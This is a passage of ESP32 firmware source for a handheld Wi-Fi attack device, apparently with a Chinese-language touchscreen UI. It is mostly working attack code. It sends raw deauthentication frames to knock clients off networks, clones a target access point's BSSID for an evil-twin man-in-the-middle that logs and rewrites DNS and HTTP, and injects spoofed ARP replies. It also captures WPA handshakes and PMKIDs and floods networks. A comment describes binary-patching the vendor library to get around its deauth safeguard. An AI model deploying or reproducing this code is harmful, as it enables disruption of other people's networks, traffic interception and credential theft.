      } else if (ptIn(x, y, 12, 138, 216, 66)) {
        if (!mitRedirect && !siteCount && !mitTarget[0]) toast("未配置站点");
        else {
          mitRedirect = !mitRedirect;
          toast(mitRedirect ? "已开启网址改写" : "已关闭网址改写");
        }
        drawRun();
      }
      break;


    default: break;
  }
}

// ---------------------------------------------------------------- toast
static void drawToast() {
  if (!toastUntil) return;
  int w = textWidthOf(toastMsg) + 28;
  if (w > 216) w = 216;
  int x = (W - w) / 2;
  card(x, 268, w, 32, 16, C_ACCENT, 175, 0);
  drawTextLimit(x + 14, 274, toastMsg, C_WHITE, w - 28);
}

static void redrawCurrent() {
  switch (screen) {
    case SC_CAL:     drawCal(); break;
    case SC_WELCOME: drawWelcome(); break;
    case SC_HOME:    drawHome(); break;
    case SC_ATTACK:  drawAttack(); break;
    case SC_APLIST:  drawApList(); break;
    case SC_RUN1:    drawRun(); break;
    case SC_PASS:    drawPass(); break;
    case SC_LOCK:    drawLock(); break;
    case SC_RUN2:    drawRun(); break;
    case SC_RUN3:    drawRun(); break;
    case SC_SITES:   drawSites(); break;
  }
}


// NOTE: deauth whitelist is bypassed by binary-patching libnet80211.a
// (tools/patch_net80211.py). Do NOT redefine ieee80211_raw_frame_sanity_check here -
// that symbol is the whole TX function, overriding it silences all raw TX.

static esp_err_t rawTx(uint8_t fc0, const uint8_t* dst, const uint8_t* bssid, uint16_t reason) {
  uint8_t f[26];
  memset(f, 0, sizeof(f));
  f[0] = fc0; f[1] = 0x00;
  memcpy(f + 4, dst, 6);
  memcpy(f + 10, bssid, 6);
  memcpy(f + 16, bssid, 6);
  f[24] = reason & 0xFF; f[25] = reason >> 8;
  return esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), true);
}

static void tryTx(const char* label, wifi_interface_t ifx, bool seq, int len, bool promisc, uint8_t fc0) {
  if (promisc) esp_wifi_set_promiscuous(true); else esp_wifi_set_promiscuous(false);
  uint8_t f[64];
  memset(f, 0, sizeof(f));
  f[0] = fc0; f[1] = 0x00;
  uint8_t uni[6] = { 0x02, 0x11, 0x22, 0x33, 0x44, 0x55 };
  uint8_t bc[6]  = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
  uint8_t bssid[6] = { 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF };
  memcpy(f + 4, uni, 6);
  memcpy(f + 10, bssid, 6);
  memcpy(f + 16, bssid, 6);
  f[24] = 7; f[25] = 0;
  if (fc0 == 0x80) { memcpy(f + 4, bc, 6); }
  esp_err_t rc = esp_wifi_80211_tx(ifx, f, len, seq);
  Serial.printf("[t] %-28s rc=%d\n", label, (int)rc);
  delay(500);
}

static void txOne(const char* label, wifi_interface_t ifx, uint8_t fc0, int len) {
  uint8_t f[128];
  memset(f, 0, sizeof(f));
  f[0] = fc0; f[1] = 0x00;
  uint8_t uni[6] = { 0x02, 0x11, 0x22, 0x33, 0x44, 0x55 };
  uint8_t bc[6]  = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
  uint8_t bssid[6] = { 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF };
  memcpy(f + 4, uni, 6);
  memcpy(f + 10, bssid, 6);
  memcpy(f + 16, bssid, 6);
  if (fc0 == 0x80 || fc0 == 0x40) memcpy(f + 4, bc, 6);
  esp_err_t rc = esp_wifi_80211_tx(ifx, f, len, true);
  Serial.printf("[t] %-30s rc=%d\n", label, (int)rc);
  delay(500);
}

static void testTx() {
  Serial.printf("[t] status=%d ch=%d\n", (int)WiFi.status(), WiFi.channel());
  esp_wifi_set_promiscuous(true);
  txOne("probe-req  0x40 sta", WIFI_IF_STA, 0x40, 40);
  txOne("probe-resp 0x50 sta", WIFI_IF_STA, 0x50, 60);
  txOne("action-CSA 0xD0 sta", WIFI_IF_STA, 0xD0, 30);
  txOne("auth       0xB0 sta", WIFI_IF_STA, 0xB0, 30);
  txOne("assoc-req  0x00 sta", WIFI_IF_STA, 0x00, 40);
  txOne("data-arp   0x08 sta", WIFI_IF_STA, 0x08, 60);
  txOne("qos-data   0x88 sta", WIFI_IF_STA, 0x88, 60);
  txOne("beacon     0x80 sta", WIFI_IF_STA, 0x80, 100);
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP("cydtest", "12345678");
  delay(600);
  Serial.printf("[t] softap ip=%s\n", WiFi.softAPIP().toString().c_str());
  txOne("deauth     0xC0 ap", WIFI_IF_AP, 0xC0, 26);
  txOne("beacon     0x80 ap", WIFI_IF_AP, 0x80, 100);
  WiFi.softAPdisconnect(true);
  esp_wifi_set_promiscuous(false);
  Serial.println("[t] done");
}

// ============================================================ serial debug
static void dumpAps() {
  for (int i = 0; i < apCount; i++)
    Serial.printf("  [%d] %-24s ch=%2d rssi=%4d flags=0x%02x\n", i, aps[i].ssid[0] ? aps[i].ssid : "(hidden)",
                  aps[i].ch, aps[i].rssi, aps[i].flags);
  Serial.printf("  %d aps\n", apCount);
}

static void printInfo() {
  Serial.printf("[info] heap=%u screen=%d wifi=%d sd=%d\n",
                (unsigned)ESP.getFreeHeap(), (int)screen, (int)WiFi.status(), (int)sdOk);
  if (WiFi.status() == WL_CONNECTED)
    Serial.printf("[info] ip=%s gw=%s ch=%d rssi=%d\n", WiFi.localIP().toString().c_str(),
                  WiFi.gatewayIP().toString().c_str(), WiFi.channel(), (int)WiFi.RSSI());
  Serial.printf("[info] apn=%d sent=%lu bad=%lu mit=%d dns=%lu http=%lu\n",
                (int)apnActive, (unsigned long)apnSent, (unsigned long)apnBad,
                (int)mitActive, (unsigned long)mitDnsN, (unsigned long)mitHttpN);
  Serial.printf("[info] cap=%d ssid=%s eapol=%lu hs=%lu pmkid=%lu lines=%lu\n",
                (int)capActive, capSsid, (unsigned long)capEapol,
                (unsigned long)capHandshake, (unsigned long)capPmkid, (unsigned long)capLines);
}

static char cmdBuf[64];
static int  cmdLen = 0;

static void probeMacSet(int idx);
static void probeBeacon(int idx);
static void probeDeauth(int idx);
static void probeBeaconOwn(int idx);

static void runCommand(char* line) {
  if (line[0] == 'i') { printInfo(); return; }
  if (line[0] == 's') { apCount = 0; wifiScanAps(); dumpAps(); return; }
  if (line[0] == 'x') { apnStop(); capStop(); deauthStop(); mitStop(); Serial.println("[cmd] stopped"); return; }
  if (line[0] == 'r') {
    SD.end(); delay(60); SPI.begin(18, 19, 23, 5);
    sdOk = SD.begin(5, SPI, 4000000);
    Serial.printf("[cmd] sd=%d\n", (int)sdOk);
    return;
  }
  if (line[0] == 'w') { Serial.printf("[cmd] sd=%d\n", (int)sdOk); return; }
  if (line[0] == 'd' && line[1] == ' ') {
    int idx = atoi(line + 2);
    if (idx < 0 || idx >= apCount) { Serial.println("[cmd] bad index"); return; }
    Serial.printf("[cmd] deauth on %s ch=%d\n", aps[idx].ssid, aps[idx].ch);
    attackIsDeauth = true;
    deauthStart(aps[idx]);
    screen = SC_RUN1; drawRun();
    return;
  }
  if ((line[0] == 'n' || line[0] == 'y' || line[0] == 'h') && line[1] == ' ' && apCount == 0)
    wifiScanAps();
  if (line[0] == 'n' && line[1] == ' ') {
    char* p = line + 2;
    char* sp = strchr(p, ' ');
    if (sp) *sp = 0;
    int idx = atoi(p);
    const char* pass = sp ? sp + 1 : "";
    if (idx < 0 || idx >= apCount) { Serial.println("[cmd] bad index"); return; }
    Serial.printf("[cmd] mit on %s\n", aps[idx].ssid);
    loadSites();
    bool ok = mitStart(aps[idx], pass);
    Serial.printf("[cmd] mit=%d dns=%u http=%u redirect=%d sites=%d\n", (int)ok,
                  (unsigned)mitDnsN, (unsigned)mitHttpN, (int)mitRedirect, siteCount);
    if (ok) { screen = SC_RUN3; drawRun(); }
    return;
  }
  if (line[0] == 'C' && line[1] == ' ') {
    // C <idx> <pass> <ssid>  : debug twin with a distinct SSID
    char* p = line + 2;
    char* s1 = strchr(p, ' ');
    if (!s1) { Serial.println("[cmd] usage: w idx pass ssid"); return; }
    *s1 = 0;
    char* s2 = strchr(s1 + 1, ' ');
    if (!s2) { Serial.println("[cmd] usage: w idx pass ssid"); return; }
    *s2 = 0;
    int idx = atoi(p);
    if (idx < 0 || idx >= apCount) { Serial.println("[cmd] bad index"); return; }
    snprintf(mitSsidOv, sizeof(mitSsidOv), "%s", s2 + 1);
    Serial.printf("[cmd] mit twin %s on %s\n", mitSsidOv, aps[idx].ssid);
    loadSites();
    bool ok = mitStart(aps[idx], s1 + 1);
    Serial.printf("[cmd] mit=%d up=%d ap=%s\n", (int)ok, (int)(WiFi.status() == WL_CONNECTED),
                  WiFi.softAPIP().toString().c_str());
    if (ok) { screen = SC_RUN3; drawRun(); }
    return;
  }
  if (line[0] == 'z' && line[1] == ' ') {
    snprintf(mitTarget, sizeof(mitTarget), "%s", line + 2);
    Serial.printf("[cmd] target=%s\n", mitTarget);
    return;
  }
  if (line[0] == 'P') {
    mitPoisonOn = !mitPoisonOn;
    Serial.printf("[cmd] lanpoison=%d sent=%lu\n", (int)mitPoisonOn, (unsigned long)mitPsnN);
    return;
  }
  if (line[0] == 'T') {
    mitRedirect = !mitRedirect;
    Serial.printf("[cmd] redirect=%d target=%s\n", (int)mitRedirect, mitTarget);
    return;
  }
  if (line[0] == 'Y') {                 // restore AP interface MAC to our own (clears NVS clone)
    uint8_t before[6], after[6], own[6];
    WiFi.macAddress(own);
    memcpy(own + 0, own, 6); own[5] |= 1;
    esp_wifi_get_mac(WIFI_IF_AP, before);
    esp_err_t rc = esp_wifi_set_mac(WIFI_IF_AP, own);
    delay(200);
    esp_wifi_get_mac(WIFI_IF_AP, after);
    Serial.printf("[Y] rc=%d before=%02X:%02X:%02X:%02X:%02X:%02X after=%02X:%02X:%02X:%02X:%02X:%02X apSta=%d\n",
                  (int)rc, before[0], before[1], before[2], before[3], before[4], before[5],
                  after[0], after[1], after[2], after[3], after[4], after[5],
                  (int)WiFi.softAPgetStationNum());
    return;
  }
  if (line[0] == 'u') {
    static bool pOn = true;
    pOn = !pOn;
    if (pOn) {
      wifi_promiscuous_filter_t flt;
      flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
      esp_wifi_set_promiscuous_filter(&flt);
      esp_wifi_set_promiscuous_rx_cb(mitSniff);
    }
    esp_err_t rc = esp_wifi_set_promiscuous(pOn);
    Serial.printf("[cmd] promisc=%d rc=%d\n", (int)pOn, (int)rc);
    return;
  }
  if (line[0] == 'U') {
    mitKickOn = !mitKickOn;
    Serial.printf("[cmd] roam=%d clients=%d kick=%lu\n", (int)mitKickOn, mitKclN,
                  (unsigned long)mitKickCnt);
    return;
  }
  if (line[0] == 'q') {
    Serial.printf("[cmd] mitActive=%d dns=%u http=%u clients=%d sites=%d\n", (int)mitActive,
                  (unsigned)mitDnsN, (unsigned)mitHttpN, (int)WiFi.softAPgetStationNum(), siteCount);
    Serial.printf("[cmd] roam=%d sniffed=%d kick=%lu target=%s\n", (int)mitKickOn, mitKclN,
                  (unsigned long)mitKickCnt, mitTarget);
    for (int i = 0; i < mitCount && i < MIT_LOG_N; i++)
      Serial.printf("  [%d] %s%s\n", i, mitLogKindAt(i) ? "http " : "dns  ", mitLogAt(i));
    return;
  }
  if (line[0] == 'y' && line[1] == ' ') {
    char* p = line + 2;
    char* sp = strchr(p, ' ');
    if (sp) *sp = 0;
    int idx = atoi(p);
    const char* pass = sp ? sp + 1 : "";
    if (idx < 0 || idx >= apCount) { Serial.println("[cmd] bad index"); return; }
    Serial.printf("[cmd] apn on %s\n", aps[idx].ssid);
    bool ok = apnStart(aps[idx], pass);
    Serial.printf("[cmd] apn=%d sent=%u bad=%u\n", (int)ok, (unsigned)apnSent, (unsigned)apnBad);
    if (ok) { screen = SC_RUN1; drawRun(); }
    return;
  }
  if (line[0] == 'h' && line[1] == ' ') {
    int idx = atoi(line + 2);
    if (idx < 0 || idx >= apCount) { Serial.println("[cmd] bad index"); return; }
    capStart(aps[idx]);
    Serial.printf("[cmd] cap=%d\n", (int)capActive);
    screen = SC_RUN2; drawRun();
    return;
  }
  if (line[0] == 'H') { capStop(); return; }
  if (line[0] == 'V') { capDump(atoi(line + 1), 6); return; }
  if (line[0] == 'W') { capStartLab("CYDTEST", 11); return; }
  if (line[0] == 'R') {
    for (int i = 0; i < apCount; i++) {
      Serial.printf("  [%d] %s ch=%d rssi=%d wpa2=%d wpa3=%d trans=%d mfpc=%d mfpr=%d rsn=",
                    i, aps[i].ssid, aps[i].ch, aps[i].rssi, !!(aps[i].flags & APF_WPA2),
                    !!(aps[i].flags & APF_WPA3), !!(aps[i].flags & APF_TRANS),
                    !!(aps[i].flags & APF_PMF), !!(aps[i].flags & APF_PMFREQ));
      int p = 36;
      while (p + 2 <= aps[i].tplLen) {
        int id = aps[i].tpl[p], ln = aps[i].tpl[p + 1];
        if (p + 2 + ln > aps[i].tplLen) break;
        if (id == 48) {
          for (int k = 0; k < ln; k++) Serial.printf("%02x", aps[i].tpl[p + 2 + k]);
          break;
        }
        p += 2 + ln;
      }
      Serial.println();
    }
    return;
  }
  if (line[0] == 'A') {
    static bool hooked = false;
    if (!hooked) {
      hooked = true;
      WiFi.onEvent([](WiFiEvent_t e) {
        if (e == ARDUINO_EVENT_WIFI_AP_STADISCONNECTED) apDiscCount++;
        if (e == ARDUINO_EVENT_WIFI_AP_STACONNECTED) apConnCount++;
      });
    }
    wifiEnsure();
    WiFi.mode(WIFI_AP);
    bool ok = WiFi.softAP("CYDTEST", "12345678", 11, 0, 4);
    Serial.printf("[A] softAP=%d ip=%s mac=%s\n", ok, WiFi.softAPIP().toString().c_str(),
                  WiFi.softAPmacAddress().c_str());
    return;
  }
  if (line[0] == '7') {
    uint8_t bssid[6] = {0x44, 0xF7, 0x70, 0xA1, 0xCD, 0x20};
    WiFi.mode(WIFI_AP);
    delay(300);
    WiFi.softAP("CYDPROB7", "12345678", 11, 0, 4);
    delay(200);
    wifi_config_t cfg;
    if (esp_wifi_get_config(WIFI_IF_AP, &cfg) == ESP_OK) {
      // IDF 5.5 removed wifi_ap_config_t.bssid / bssid_set, so BSSID cloning cannot
      // go through the config path any more.
      esp_err_t rc = esp_wifi_set_config(WIFI_IF_AP, &cfg);
      (void)bssid;
      Serial.printf("[7] cfg rc=%d\n", (int)rc);
    }
    delay(300);
    uint8_t now[6] = {0};
    esp_wifi_get_mac(WIFI_IF_AP, now);
    Serial.printf("[7] mac=%02X:%02X:%02X:%02X:%02X:%02X softAPmac=%s\n", now[0], now[1], now[2],
                  now[3], now[4], now[5], WiFi.softAPmacAddress().c_str());
    return;
  }
  if (line[0] == '6') {
    // Clone a foreign AP's BSSID into our AP interface before softAP starts.
    uint8_t bssid[6] = {0x44, 0xF7, 0x70, 0xA1, 0xCD, 0x20};
    WiFi.mode(WIFI_AP);
    delay(400);
    esp_err_t rc = esp_wifi_set_mac(WIFI_IF_AP, bssid);
    uint8_t now[6] = {0};
    esp_wifi_get_mac(WIFI_IF_AP, now);
    Serial.printf("[6] set_mac rc=%d eff=%02X:%02X:%02X:%02X:%02X:%02X\n", (int)rc, now[0], now[1],
                  now[2], now[3], now[4], now[5]);
    bool ok = WiFi.softAP("CYDPROB6", "12345678", 11, 0, 4);
    Serial.printf("[6] softAP=%d mac=%s\n", ok, WiFi.softAPmacAddress().c_str());
    return;
  }
  if (line[0] == '5') {
    // Change the STA MAC to a foreign BSSID, then beacon from it. Tests identity spoofing.
    uint8_t bssid[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x77};
    wifi_mode_t mode = WIFI_MODE_NULL;
    esp_wifi_get_mode(&mode);
    if (mode != WIFI_MODE_STA) {
      WiFi.disconnect(true);
      WiFi.mode(WIFI_STA);
      delay(400);
    }
    esp_err_t mrc = esp_wifi_set_mac(WIFI_IF_STA, bssid);
    uint8_t now[6] = {0};
    esp_wifi_get_mac(WIFI_IF_STA, now);
    esp_wifi_set_channel(11, WIFI_SECOND_CHAN_NONE);
    Serial.printf("[5] set_mac rc=%d eff=%02X:%02X:%02X:%02X:%02X:%02X\n", (int)mrc, now[0], now[1],
                  now[2], now[3], now[4], now[5]);
    const char* nm = "CYDPROB6";
    uint8_t f[128];
    int n = 0;
    f[n++] = 0x80; f[n++] = 0x00; f[n++] = 0x00; f[n++] = 0x00;
    for (int i = 0; i < 6; i++) f[n++] = 0xFF;
    for (int i = 0; i < 6; i++) f[n++] = now[i];
    for (int i = 0; i < 6; i++) f[n++] = now[i];
    f[n++] = 0x10; f[n++] = 0x00;
    for (int i = 0; i < 8; i++) f[n++] = 0x00;
    f[n++] = 0x64; f[n++] = 0x00;
    f[n++] = 0x11; f[n++] = 0x04;
    f[n++] = 0x00; f[n++] = 8;
    memcpy(f + n, nm, 8); n += 8;
    f[n++] = 0x01; f[n++] = 8;
    f[n++] = 0x82; f[n++] = 0x84; f[n++] = 0x8b; f[n++] = 0x96;
    f[n++] = 0x0c; f[n++] = 0x12; f[n++] = 0x18; f[n++] = 0x24;
    f[n++] = 0x03; f[n++] = 1; f[n++] = 11;
    int ok = 0, fail = 0;
    for (int i = 0; i < 1000; i++) {
      if (esp_wifi_80211_tx(WIFI_IF_STA, f, n, true) == ESP_OK) ok++; else fail++;
      delay(10);
    }
    Serial.printf("[5] spoofed beacons ok=%d fail=%d\n", ok, fail);
    return;
  }
  if (line[0] == '4') {
    // Spoof another AP's BSSID from our AP interface: tests whether addr2 is enforced.
    uint8_t bssid[6] = {0x44, 0xF7, 0x70, 0xA1, 0xCD, 0x20};
    const char* nm = "CYDPROB4";
    uint8_t f[128];
    int n = 0;
    f[n++] = 0x80; f[n++] = 0x00; f[n++] = 0x00; f[n++] = 0x00;
    for (int i = 0; i < 6; i++) f[n++] = 0xFF;
    for (int i = 0; i < 6; i++) f[n++] = bssid[i];
    for (int i = 0; i < 6; i++) f[n++] = bssid[i];
    f[n++] = 0x10; f[n++] = 0x00;
    for (int i = 0; i < 8; i++) f[n++] = 0x00;
    f[n++] = 0x64; f[n++] = 0x00;
    f[n++] = 0x11; f[n++] = 0x04;
    f[n++] = 0x00; f[n++] = 8;
    memcpy(f + n, nm, 8); n += 8;
    f[n++] = 0x01; f[n++] = 8;
    f[n++] = 0x82; f[n++] = 0x84; f[n++] = 0x8b; f[n++] = 0x96;
    f[n++] = 0x0c; f[n++] = 0x12; f[n++] = 0x18; f[n++] = 0x24;
    uint8_t ch = 11; wifi_second_chan_t sc = WIFI_SECOND_CHAN_NONE;
    esp_wifi_get_channel(&ch, &sc);
    f[n++] = 0x03; f[n++] = 1; f[n++] = ch;
    int ok = 0, fail = 0;
    for (int i = 0; i < 1000; i++) {
      esp_err_t rc = esp_wifi_80211_tx(WIFI_IF_AP, f, n, true);
      if (rc == ESP_OK) ok++; else fail++;
      delay(10);
    }
    Serial.printf("[4] spoof beacons ok=%d fail=%d ch=%d\n", ok, fail, (int)ch);
    return;
  }
  if (line[0] == '3') {
    // Same as P but sent from the STA interface while associated (tests spoofed TX on air).
    uint8_t bssid[6] = {0x02, 0xAA, 0xBB, 0xCC, 0xDD, 0x73};
    const char* nm = "CYDPROB3";
    uint8_t f[128];
    int n = 0;
    f[n++] = 0x80; f[n++] = 0x00; f[n++] = 0x00; f[n++] = 0x00;
    for (int i = 0; i < 6; i++) f[n++] = 0xFF;
    for (int i = 0; i < 6; i++) f[n++] = bssid[i];
    for (int i = 0; i < 6; i++) f[n++] = bssid[i];
    f[n++] = 0x10; f[n++] = 0x00;
    for (int i = 0; i < 8; i++) f[n++] = 0x00;
    f[n++] = 0x64; f[n++] = 0x00;
    f[n++] = 0x11; f[n++] = 0x04;
    f[n++] = 0x00; f[n++] = 8;
    memcpy(f + n, nm, 8); n += 8;
    f[n++] = 0x01; f[n++] = 8;
    f[n++] = 0x82; f[n++] = 0x84; f[n++] = 0x8b; f[n++] = 0x96;
    f[n++] = 0x0c; f[n++] = 0x12; f[n++] = 0x18; f[n++] = 0x24;
    uint8_t ch = 11; wifi_second_chan_t sc = WIFI_SECOND_CHAN_NONE;
    esp_wifi_get_channel(&ch, &sc);
    f[n++] = 0x03; f[n++] = 1; f[n++] = ch;
    int ok = 0, fail = 0;
    for (int i = 0; i < 1000; i++) {
      esp_err_t rc = esp_wifi_80211_tx(WIFI_IF_STA, f, n, true);
      if (rc == ESP_OK) ok++; else fail++;
      delay(10);
    }
    Serial.printf("[3] sta beacons ok=%d fail=%d ch=%d\n", ok, fail, (int)ch);
    return;
  }
  if (line[0] == '2') {
    // Unicast probe: beacon addressed to a specific MAC. Tests whether raw unicast TX leaves the radio.
    uint8_t dst[6] = {0x98, 0x5F, 0x41, 0x83, 0x6F, 0x44};
    uint8_t bssid[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x66};
    const char* nm = "CYDPROB2";
    uint8_t f[128];
    int n = 0;
    f[n++] = 0x80; f[n++] = 0x00; f[n++] = 0x00; f[n++] = 0x00;
    for (int i = 0; i < 6; i++) f[n++] = dst[i];
    for (int i = 0; i < 6; i++) f[n++] = bssid[i];
    for (int i = 0; i < 6; i++) f[n++] = bssid[i];
    f[n++] = 0x10; f[n++] = 0x00;
    for (int i = 0; i < 8; i++) f[n++] = 0x00;
    f[n++] = 0x64; f[n++] = 0x00;
    f[n++] = 0x11; f[n++] = 0x04;
    f[n++] = 0x00; f[n++] = 8;
    memcpy(f + n, nm, 8); n += 8;
    f[n++] = 0x01; f[n++] = 8;
    f[n++] = 0x82; f[n++] = 0x84; f[n++] = 0x8b; f[n++] = 0x96;
    f[n++] = 0x0c; f[n++] = 0x12; f[n++] = 0x18; f[n++] = 0x24;
    uint8_t ch = 11; wifi_second_chan_t sc = WIFI_SECOND_CHAN_NONE;
    esp_wifi_get_channel(&ch, &sc);
    f[n++] = 0x03; f[n++] = 1; f[n++] = ch;
    int ok = 0, fail = 0;
    for (int i = 0; i < 800; i++) {
      esp_err_t rc = esp_wifi_80211_tx(WIFI_IF_AP, f, n, true);
      if (rc == ESP_OK) ok++; else fail++;
      delay(10);
    }
    Serial.printf("[2] unicast beacons ok=%d fail=%d ch=%d\n", ok, fail, (int)ch);
    return;
  }
  if (line[0] == 'P') {
    // Air proof: broadcast a fake beacon with a unique SSID and see if other devices hear it.
    uint8_t bssid[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
    const char* nm = "CYDPROBE";
    uint8_t f[128];
    int n = 0;
    n = 0;
    f[n++] = 0x80; f[n++] = 0x00; f[n++] = 0x00; f[n++] = 0x00;
    for (int i = 0; i < 6; i++) f[n++] = 0xFF;
    for (int i = 0; i < 6; i++) f[n++] = bssid[i];
    for (int i = 0; i < 6; i++) f[n++] = bssid[i];
    f[n++] = 0x10; f[n++] = 0x00;
    for (int i = 0; i < 8; i++) f[n++] = 0x00;
    f[n++] = 0x64; f[n++] = 0x00;
    f[n++] = 0x11; f[n++] = 0x04;
    f[n++] = 0x00; f[n++] = 8;
    memcpy(f + n, nm, 8); n += 8;
    f[n++] = 0x01; f[n++] = 8;
    f[n++] = 0x82; f[n++] = 0x84; f[n++] = 0x8b; f[n++] = 0x96;
    f[n++] = 0x0c; f[n++] = 0x12; f[n++] = 0x18; f[n++] = 0x24;
    uint8_t ch = 11;
    wifi_second_chan_t sc = WIFI_SECOND_CHAN_NONE;
    esp_wifi_get_channel(&ch, &sc);
    f[n++] = 0x03; f[n++] = 1; f[n++] = ch;
    int ok = 0;
    for (int i = 0; i < 1500; i++) {
      if (esp_wifi_80211_tx(WIFI_IF_AP, f, n, true) == ESP_OK) ok++;
      delay(10);
    }
    Serial.printf("[P] beacons sent ok=%d len=%d ch=%d ssid=CYDPROBE\n", ok, n, (int)ch);
    return;
  }
  if (line[0] == 'E') {
    Serial.printf("[E] apDisc=%d\n", apDiscCount);
    return;
  }
  if (line[0] == 'L') {
    esp_wifi_set_promiscuous(true);
    delay(50);
    uint8_t apm[6];
    esp_wifi_get_mac(WIFI_IF_AP, apm);
    for (int round = 0; round < 400; round++) {
      wifi_sta_list_t st;
      memset(&st, 0, sizeof(st));
      if (esp_wifi_ap_get_sta_list(&st) == ESP_OK) {
        for (int i = 0; i < st.num && i < 8; i++) {
          for (int rep = 0; rep < 3; rep++) {
            uint8_t f[26];
            memset(f, 0, sizeof(f));
            f[0] = 0xC0; f[1] = 0x00;
            memcpy(f + 4, st.sta[i].mac, 6);
            memcpy(f + 10, apm, 6);
            memcpy(f + 16, apm, 6);
            f[24] = 7;
            esp_wifi_80211_tx(WIFI_IF_AP, f, 26, true);
          }
        }
      }
      if ((round % 50) == 0) Serial.printf("[L] round=%d num=%d\n", round, (int)WiFi.softAPgetStationNum());
      delay(12);
    }
    Serial.printf("[L] done num=%d disc=%d conn=%d\n", (int)WiFi.softAPgetStationNum(),
                  apDiscCount, apConnCount);
    return;
  }
  if (line[0] == 'K') {
    wifi_sta_list_t st;
    memset(&st, 0, sizeof(st));
    esp_err_t r = esp_wifi_ap_get_sta_list(&st);
    Serial.printf("[K] sta=%d rc=%d\n", st.num, (int)r);
    uint8_t apm[6];
    esp_wifi_get_mac(WIFI_IF_AP, apm);
    for (int i = 0; i < st.num && i < 8; i++) {
      uint8_t f[26];
      memset(f, 0, sizeof(f));
      f[0] = 0xC0; f[1] = 0x00;
      memcpy(f + 4, st.sta[i].mac, 6);
      memcpy(f + 10, apm, 6);
      memcpy(f + 16, apm, 6);
      f[24] = 7;
      esp_err_t rc = esp_wifi_80211_tx(WIFI_IF_AP, f, 26, true);
      Serial.printf("[K] deauth %02X:%02X:%02X:%02X:%02X:%02X rc=%d\n", st.sta[i].mac[0],
                    st.sta[i].mac[1], st.sta[i].mac[2], st.sta[i].mac[3], st.sta[i].mac[4],
                    st.sta[i].mac[5], (int)rc);
    }
    delay(500);
    Serial.printf("[K] after num=%d\n", (int)WiFi.softAPgetStationNum());
    return;
  }
  if (line[0] == 'I') {
    // L2 relay probe: inject an 802.3 ARP reply to a client of our own soft AP.
    wifiEnsure();
    WiFi.mode(WIFI_AP);
    if (WiFi.softAPIP() == IPAddress(0, 0, 0, 0)) WiFi.softAP("CYDTEST", "12345678", 11, 0, 4);
    delay(200);
    wifi_sta_list_t st;
    memset(&st, 0, sizeof(st));
    esp_wifi_ap_get_sta_list(&st);
    uint8_t apm[6];
    esp_wifi_get_mac(WIFI_IF_AP, apm);
    IPAddress cipa(192, 168, 4, 2);
    if (line[1] == ' ') cipa.fromString(line + 2);
    int ok = 0, bad = 0;
    for (int i = 0; i < st.num && i < 4; i++) {
      uint32_t cip = ipToU32(cipa);
      uint32_t fake = ipToU32(IPAddress(192, 168, 4, 1));
      for (int r = 0; r < 120; r++) {
        uint8_t f[42];
        memcpy(f, st.sta[i].mac, 6);
        memcpy(f + 6, apm, 6);
        f[12] = 0x08; f[13] = 0x06;
        uint8_t* a = f + 14;
        a[0] = 0; a[1] = 1; a[2] = 0x08; a[3] = 0; a[4] = 6; a[5] = 4; a[6] = 0; a[7] = 2;
        uint8_t fakeMac[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
        memcpy(a + 8, fakeMac, 6);
        memcpy(a + 14, &fake, 4);
        memcpy(a + 18, st.sta[i].mac, 6);
        memcpy(a + 24, &cip, 4);
        esp_err_t rc = esp_wifi_internal_tx(WIFI_IF_AP, f, sizeof(f));
        if (rc == ESP_OK) ok++; else bad++;
        delay(4);
      }
      Serial.printf("[I] dst=%02X:%02X:%02X:%02X:%02X:%02X ip=%u.%u.%u.%u ok=%d bad=%d\n",
                    st.sta[i].mac[0], st.sta[i].mac[1], st.sta[i].mac[2], st.sta[i].mac[3],
                    st.sta[i].mac[4], st.sta[i].mac[5], (unsigned)(cip & 0xFF),
                    (unsigned)((cip >> 8) & 0xFF), (unsigned)((cip >> 16) & 0xFF),
                    (unsigned)((cip >> 24) & 0xFF), ok, bad);
    }
    Serial.printf("[I] num=%d apmac=%02X:%02X:%02X:%02X:%02X:%02X\n", st.num, apm[0], apm[1],
                  apm[2], apm[3], apm[4], apm[5]);
    return;
  }
  if (line[0] == 'D') {
    // On-air proof: spoof a deauth from the AP to our own MAC. If the frame really
    // leaves the radio, our own association drops within a few hundred ms.
    uint8_t f[26];
    memset(f, 0, sizeof(f));
    f[0] = 0xC0; f[1] = 0x00;
    memcpy(f + 4, ownMac, 6);
    memcpy(f + 10, deauthTarget.bssid, 6);
    memcpy(f + 16, deauthTarget.bssid, 6);
    f[24] = 7;
    esp_err_t rc = esp_wifi_80211_tx(WIFI_IF_STA, f, 26, true);
    Serial.printf("[D] deauth->self rc=%d ch=%d status_before=%d\n", (int)rc, deauthTarget.ch, (int)WiFi.status());
    delay(700);
    Serial.printf("[D] status_after=%d\n", (int)WiFi.status());
    return;
  }
  if (line[0] == 'G' && line[1] == ' ') { mitSelfTest(line + 2); return; }
  if (line[0] == 'J' && line[1] == ' ') {
    int idx = atoi(line + 2);
    char* pp = strchr(line + 2, ' ');
    if (idx < 0 || idx >= apCount || !pp) { Serial.println("[cmd] bad args"); return; }
    while (*pp == ' ') pp++;
    wifiEnsure();
    WiFi.mode(WIFI_STA);
    WiFi.begin(aps[idx].ssid, pp);
    uint32_t t0 = millis();
    while (WiFi.status() != WL_CONNECTED && millis() - t0 < 15000) delay(50);
    Serial.printf("[join] %s ip=%s gw=%s ch=%d\n", aps[idx].ssid,
                  WiFi.localIP().toString().c_str(), WiFi.gatewayIP().toString().c_str(), WiFi.channel());
    return;
  }
  if (line[0] == 'f' && line[1] == ' ') {
    int idx = atoi(line + 2);
    char* pp = strchr(line + 2, ' ');
    if (idx < 0 || idx >= apCount || !pp) { Serial.println("[cmd] bad args"); return; }
    while (*pp == ' ') pp++;
    Serial.printf("[cmd] flood %s\n", aps[idx].ssid);
    floodStart(aps[idx], pp);
    return;
  }
